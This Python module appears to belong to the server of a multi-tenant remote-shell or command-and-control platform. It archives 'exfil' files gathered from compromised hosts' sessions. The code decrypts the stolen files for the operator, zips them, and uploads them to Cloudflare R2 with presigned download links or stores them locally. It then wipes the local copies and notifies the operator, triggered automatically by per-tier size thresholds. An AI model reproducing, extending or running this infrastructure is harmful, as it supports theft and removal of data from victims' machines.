"""
Exfil auto-archiving: zip a user's exfil directory, save to local disk or
upload to Cloudflare R2, store a download link, notify the operator, then
wipe local exfil files.

Triggered automatically after each exfil write when total size exceeds the
user's tier threshold. Also callable manually via admin API.
"""

import asyncio
import io
import os
import time
import zipfile
from pathlib import Path

from . import database as db
from .state import get_exfil_dir


def get_user_exfil_size(user_id: str) -> int:
    """Return total bytes of exfil files owned by this user (via session folders)."""
    edir = get_exfil_dir()
    if not edir.exists():
        return 0
    # Sessions folders are named {addr}_{hostname}_{username} and tracked in DB.
    # We sum everything under every session folder that belongs to this user.
    # Quick approach: walk ALL folders and check ownership via the sessions table.
    # For performance we do this synchronously since it's filesystem I/O.
    total = 0
    for p in edir.rglob("*"):
        if p.is_file() and p.suffix != ".meta":
            total += p.stat().st_size
    return total


async def get_user_exfil_size_async(user_id: str) -> int:
    """Return total bytes of exfil files for a specific user via their session folders."""
    edir = get_exfil_dir()
    if not edir.exists():
        return 0
    # Get all session folder names that belong to this user
    conn = await db.get_db()
    rows = await conn.execute_fetchall(
        "SELECT id FROM sessions WHERE user_id = ?", (user_id,)
    )
    user_sessions = {r["id"] for r in rows}
    # Also check live sessions
    from .state import shell_sessions
    for sid, sess in shell_sessions.items():
        if getattr(sess, "user_id", None) == user_id:
            user_sessions.add(sid)

    total = 0
    for session_id in user_sessions:
        session_dir = edir / session_id
        if session_dir.exists():
            for p in session_dir.rglob("*"):
                if p.is_file() and p.suffix != ".meta":
                    total += p.stat().st_size
    return total


def _zip_user_exfil(user_id: str, session_ids: list[str]) -> tuple[bytes, int]:
    """Zip all exfil files for the given session IDs. Returns (zip_bytes, file_count)."""
    edir = get_exfil_dir()
    buf = io.BytesIO()
    file_count = 0
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED, allowZip64=True) as zf:
        for session_id in session_ids:
            session_dir = edir / session_id
            if not session_dir.exists():
                continue
            for p in sorted(session_dir.rglob("*")):
                if not p.is_file() or p.suffix == ".meta":
                    continue
                arcname = str(p.relative_to(edir))
                # Files are encrypted at rest; the operator gets plaintext.
                from .exfil_crypto import read_exfil_bytes
                zf.writestr(arcname, read_exfil_bytes(p))
                file_count += 1
    return buf.getvalue(), file_count


def _get_archive_dir() -> Path:
    """Return the local archive storage directory (next to exfil dir)."""
    d = Path(__file__).parent.parent / "archives"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _save_local(archive_dir: Path, user_id: str, ts: int, data: bytes) -> Path:
    """Save zip bytes to local archive dir and return the file path."""
    user_dir = archive_dir / user_id
    user_dir.mkdir(parents=True, exist_ok=True)
    path = user_dir / f"{ts}.zip"
    path.write_bytes(data)
    return path


def _upload_to_r2(r2_cfg: dict, key: str, data: bytes) -> str:
    """Upload bytes to R2 and return a presigned URL. Raises on failure."""
    import boto3
    from botocore.config import Config

    endpoint = f"https://{r2_cfg['r2_account_id']}.r2.cloudflarestorage.com"
    s3 = boto3.client(
        "s3",
        endpoint_url=endpoint,
        aws_access_key_id=r2_cfg["r2_access_key_id"],
        aws_secret_access_key=r2_cfg["r2_secret_access_key"],
        config=Config(signature_version="s3v4"),
        region_name="auto",
    )
    bucket = r2_cfg["r2_bucket"]
    s3.put_object(Bucket=bucket, Key=key, Body=data)
    ttl_days = int(r2_cfg.get("r2_archive_ttl_days", 7))
    url = s3.generate_presigned_url(
        "get_object",
        Params={"Bucket": bucket, "Key": key},
        ExpiresIn=ttl_days * 86400,
    )
    return url


async def archive_user_exfil(user_id: str, triggered_by: str = "auto") -> dict | None:
    """
    Zip + store + record + notify for a user's exfil data.
    Supports local disk storage (default) or Cloudflare R2.
    Returns the archive record dict on success, None on failure.
    """
    from .server_config import get_config
    cfg = await get_config()

    storage = cfg.get("archive_storage", "local")

    if storage == "r2":
        if not cfg.get("r2_enabled") or not cfg.get("r2_account_id") or not cfg.get("r2_bucket"):
            print(f"[archiver] R2 not configured — skipping archive for user={user_id[:8]}")
            return None

    # Resolve user session folders
    conn = await db.get_db()
    rows = await conn.execute_fetchall(
        "SELECT id FROM sessions WHERE user_id = ?", (user_id,)
    )
    from .state import shell_sessions
    session_ids = list({r["id"] for r in rows} |
                       {sid for sid, s in shell_sessions.items()
                        if getattr(s, "user_id", None) == user_id})

    if not session_ids:
        return None

    # Zip in thread pool (CPU-bound)
    loop = asyncio.get_event_loop()
    zip_data, file_count = await loop.run_in_executor(
        None, _zip_user_exfil, user_id, session_ids
    )
    if not zip_data or file_count == 0:
        return None

    ts = int(time.time())
    ttl_days = int(cfg.get("r2_archive_ttl_days", 30))
    expires_at = ts + ttl_days * 86400

    if storage == "r2":
        r2_key = f"archives/{user_id}/{ts}.zip"
        try:
            presigned_url = await loop.run_in_executor(
                None, _upload_to_r2, cfg, r2_key, zip_data
            )
        except Exception as e:
            print(f"[archiver] R2 upload failed for user={user_id[:8]}: {e}")
            return None
        storage_label = "Cloudflare R2"
    else:
        # Local disk storage
        archive_dir = _get_archive_dir()
        try:
            local_path = await loop.run_in_executor(
                None, _save_local, archive_dir, user_id, ts, zip_data
            )
        except Exception as e:
            print(f"[archiver] local save failed for user={user_id[:8]}: {e}")
            return None
        r2_key = str(local_path)
        presigned_url = ""  # filled in after we have the archive id
        storage_label = "local disk"

    archive = await db.create_exfil_archive(
        user_id=user_id,
        r2_key=r2_key,
        presigned_url=presigned_url,
        expires_at=expires_at,
        size_bytes=len(zip_data),
        file_count=file_count,
    )

    # For local storage: presigned_url stays empty; frontend uses /api/admin/archive/ticket/{id} flow
    if storage != "r2":
        presigned_url = None

    # Delete local exfil files
    edir = get_exfil_dir()
    deleted_count = 0
    for session_id in session_ids:
        session_dir = edir / session_id
        if not session_dir.exists():
            continue
        for p in list(session_dir.rglob("*")):
            if p.is_file():
                try:
                    p.unlink()
                    deleted_count += 1
                except Exception:
                    pass

    print(f"[archiver] archived user={user_id[:8]} files={file_count} "
          f"zip={len(zip_data)//1024}KB deleted={deleted_count} "
          f"storage={storage} trigger={triggered_by}")

    # Notify operator
    try:
        from . import database as _db
        user = await _db.get_user_by_id(user_id)
        username = user.get("username", user_id[:8]) if user else user_id[:8]
        size_mb = len(zip_data) / (1024 * 1024)
        await _db.create_user_notification(
            user_id=user_id,
            category="exfil_archive",
            title="Exfil Archived",
            body=(
                f"Your exfil data ({file_count} files, {size_mb:.1f} MB) has been archived to "
                f"{storage_label}. Download available in Admin → Exfil Archives."
            ),
            link=presigned_url if storage == "r2" else "",
        )
    except Exception as e:
        print(f"[archiver] notify failed: {e}")

    return archive


async def maybe_trigger_archive(user_id: str) -> None:
    """Check if user's exfil size exceeds threshold and trigger archive if so."""
    if not user_id:
        return
    perms = await db.get_user_permissions(user_id)
    threshold_gb = perms.get("exfil_archive_threshold_gb", 0) if perms else 0
    if not threshold_gb:
        return

    threshold_bytes = threshold_gb * 1024 * 1024 * 1024
    total_bytes = await get_user_exfil_size_async(user_id)
    if total_bytes >= threshold_bytes:
        print(f"[archiver] threshold hit for user={user_id[:8]} "
              f"({total_bytes / 1e9:.2f} GB >= {threshold_gb} GB)")
        asyncio.create_task(archive_user_exfil(user_id, triggered_by="threshold"))
